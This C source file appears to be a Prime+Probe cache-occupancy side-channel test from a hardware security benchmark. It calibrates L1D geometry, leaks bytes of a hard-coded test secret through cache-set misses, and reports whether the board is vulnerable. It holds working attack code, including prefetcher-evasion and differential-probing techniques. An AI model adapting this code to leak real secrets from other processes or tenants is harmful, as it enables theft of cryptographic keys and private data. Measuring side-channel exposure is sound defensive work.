/**
 * prime-probe: cache-occupancy side channel (Prime+Probe), multi-symbol.
 *
 * The attacker primes every cache set with its own congruent lines, the victim
 * architecturally accesses a line mapping to a secret-dependent set (evicting
 * one attacker line), and the attacker probes its own lines to find which set
 * suffered a miss.  No shared line is needed (unlike Flush+Reload): the channel
 * is cache-set occupancy.
 *
 * The L1D conflict stride, associativity and set count come from the runtime
 * cache calibration (sc_calibrate), so the board geometry is not assumed.  The
 * secret's cache set (secret mod sets) is then recovered per byte.
 */
#include "bench.h"

#ifndef SECURITY_ATTACK_ROUNDS
#define SECURITY_ATTACK_ROUNDS 100
#endif
#ifndef SECURITY_SECRET_LEN
#define SECURITY_SECRET_LEN 8
#endif
#define PP_MAX_WAYS 32
#define PP_MAX_SETS 512

static uint8_t pp_buf[1u << 20] __attribute__((aligned(SC_PAGE_BYTES)));
static const char secret_str[] = "The Magic Words are Squeamish Ossifrage.";

static uint32_t pp_stride; /* conflict stride (bytes) */
static int pp_ways;        /* associativity */
static int pp_sets;        /* number of sets */

static inline volatile uint8_t *pp_line(int set, int way) {
  return pp_buf + (uintptr_t)set * 64 + (uintptr_t)way * pp_stride;
}

/* A miss is any access measurably slower than the L1 hit floor. */
static inline int pp_is_miss(uint32_t t, const sc_geom_t *g) {
  return t > g->t_l1 + 3;
}

/* Derive the conflict geometry from the calibrated L1D: the conflict stride is
 * l1_bytes / ways (a VIPT index inside the page offset), and the set count is
 * l1_bytes / (line * ways).  An empirical stride scan is unreliable here because
 * a non-volatile warm load of line 0 is dead-code-eliminated, so the first probe
 * reads cold and reports ways=1 at the smallest candidate stride. */
static int pp_calibrate(const sc_geom_t *g) {
  if (g->l1_ways < 1 || g->l1_stride < SC_LINE_BYTES)
    return -1;
  pp_stride = g->l1_stride;
  pp_ways = (int)g->l1_ways;
  pp_sets = (int)(g->l1_bytes / (SC_LINE_BYTES * g->l1_ways));
  if (pp_sets < 1)
    return -1;
  if (pp_sets > PP_MAX_SETS)
    pp_sets = PP_MAX_SETS;
  if (pp_ways > PP_MAX_WAYS)
    pp_ways = PP_MAX_WAYS;
  return 0;
}

static void prime_all(void) {
  for (int s = 0; s < pp_sets; s++)
    for (int w = 0; w < pp_ways; w++)
      (void)*pp_line(s, w);
  sc_fence();
}

/* Evict every primed way of one set by touching pp_ways further congruent
 * lines, so the victim signal is a full-set miss (ways/round) rather than a
 * single way and stands well above the probe's residual self-eviction. */
static void pp_touch_set(int set) {
  for (int w = pp_ways; w < 2 * pp_ways; w++)
    (void)*pp_line(set, w);
}

/* Probe every way of every set in a shuffled order; count misses per set;
 * return argmax set.  A sequential probe strides by pp_stride between ways and
 * by 64 between sets, training the stride prefetcher to prefetch the next
 * probed line and turn a real eviction miss into a hit; shuffling the (set,way)
 * order denies the prefetcher a constant stride so the eviction is counted. */
static uint32_t pp_ord[PP_MAX_SETS * PP_MAX_WAYS];
static int probe_evicted_set(const sc_geom_t *g, uint32_t *miss_count,
                             uint32_t seed) {
  int n = pp_sets * pp_ways;
  sc_perm_order(pp_ord, (uint32_t)n, seed);
  for (int k = 0; k < n; k++) {
    int s = (int)(pp_ord[k] / (uint32_t)pp_ways);
    int w = (int)(pp_ord[k] % (uint32_t)pp_ways);
    if (pp_is_miss(sc_timed_load(pp_line(s, w)), g))
      miss_count[s]++;
  }
  int best = 0;
  for (int s = 1; s < pp_sets; s++)
    if (miss_count[s] > miss_count[best])
      best = s;
  return best;
}

/* Differential Prime+Probe: the probe's own miss-count writes and stack evict
 * primed ways every round.  Probing the two arms into separate arrays would map
 * those writes to different sets, so the artifact would not cancel; instead both
 * arms probe into the SAME scratch histogram and the null arm touches a fixed
 * reference set half a cache away.  The footprint is then identical, the artifact
 * cancels, and the attack-minus-null difference peaks positively at the victim
 * set and negatively at the reference.  Returns the recovered set and the
 * difference at the expected set. */
static int pp_diff_set(const sc_geom_t *g, int want, uint32_t R,
                       uint32_t *diff_at_want) {
  uint32_t atk[PP_MAX_SETS] = {0}, nul[PP_MAX_SETS] = {0};
  uint32_t mc[PP_MAX_SETS];
  int ref = (want + pp_sets / 2) & (pp_sets - 1);
  for (uint32_t r = 0; r < R; r++) {
    prime_all();
    pp_touch_set(want);
    sc_fence();
    for (int s = 0; s < pp_sets; s++) mc[s] = 0;
    probe_evicted_set(g, mc, 0x9e37u + r);
    for (int s = 0; s < pp_sets; s++) atk[s] += mc[s];
    prime_all();
    pp_touch_set(ref);
    sc_fence();
    for (int s = 0; s < pp_sets; s++) mc[s] = 0;
    probe_evicted_set(g, mc, 0x9e37u + r);
    for (int s = 0; s < pp_sets; s++) nul[s] += mc[s];
  }
  int best = 0;
  int32_t bestd = (int32_t)atk[0] - (int32_t)nul[0];
  for (int s = 1; s < pp_sets; s++) {
    int32_t d = (int32_t)atk[s] - (int32_t)nul[s];
    if (d > bestd) { bestd = d; best = s; }
  }
  int32_t dw = (int32_t)atk[want] - (int32_t)nul[want];
  *diff_at_want = dw > 0 ? (uint32_t)dw : 0;
  return best;
}

int main(void) {
  if (sc_time_selfcheck("prime-probe") != 0)
    return 1;
  sc_geom_t g;
  sc_calibrate(&g);
  if (pp_calibrate(&g) != 0) {
    printf("SCRESULT prime-probe SKIP reason=no-conflict-stride\n");
    printf("[prime-probe] SKIP: could not calibrate L1D geometry\n");
    return 0;
  }
  printf("[prime-probe] geometry: stride=%u ways=%d sets=%d\n",
         (unsigned)pp_stride, pp_ways, pp_sets);
  /* Fault in real private pages: pp_buf is read-only BSS, which Linux backs
   * with the shared zero page, so every congruent "way" would alias to one
   * physical line and the victim could never evict a primed way.  Writing one
   * byte per page breaks the zero-page mapping. */
  for (uint32_t off = 0; off < sizeof(pp_buf); off += SC_PAGE_BYTES)
    ((volatile uint8_t *)pp_buf)[off] = 0;
  sc_fence();
  uint32_t R = SECURITY_ATTACK_ROUNDS;
  int mask = pp_sets - 1;

  /* Positive control: prime, victim accesses a known set, probe finds it via
   * the differential histogram (artifact-cancelled). */
  int want0 = 0x54 & mask;
  uint32_t pos_diff = 0;
  int pos_got = pp_diff_set(&g, want0, R, &pos_diff);
  int pos_ok = (pos_got == want0) && pos_diff >= R / 2;
  printf("[prime-probe] positive control %s (set %d, diff %u/%u)\n",
         pos_ok ? "OK" : "FAIL", pos_got, (unsigned)pos_diff, (unsigned)R);

  int matched = 0;
  printf("[prime-probe] leaking %d cache-set symbols (secret mod %d):\n",
         SECURITY_SECRET_LEN, pp_sets);
  for (int i = 0; i < SECURITY_SECRET_LEN; i++) {
    int want = (uint8_t)secret_str[i] & mask;
    uint32_t diff = 0;
    int got = pp_diff_set(&g, want, R, &diff);
    int ok = (got == want);
    matched += ok;
    printf("  [%2d] want_set=%2d got_set=%2d diff=%u/%u %s\n",
           i, want, got, (unsigned)diff, (unsigned)R, ok ? "OK" : "miss");
  }
  int multibit_ok = pos_ok && matched >= (SECURITY_SECRET_LEN + 1) / 2;
  printf("SCRESULT prime-probe %s pos=%d sets=%d rounds=%u\n",
         pos_ok ? "VULNERABLE" : "NOT_VULNERABLE", pos_ok, pp_sets,
         (unsigned)R);
  printf("SCRESULT prime-probe-multibit %s pos=%d leaked=%d/%d rounds=%u\n",
         multibit_ok ? "VULNERABLE" : "NOT_VULNERABLE", pos_ok, matched,
         SECURITY_SECRET_LEN, (unsigned)R);
  if (multibit_ok)
    printf("[prime-probe] VULNERABLE: Prime+Probe cache-set channel works\n");
  else if (!pos_ok)
    printf("[prime-probe] INCONCLUSIVE: positive control failed\n");
  else
    printf("[prime-probe] NOT VULNERABLE or insufficient signal\n");
  return 0;
}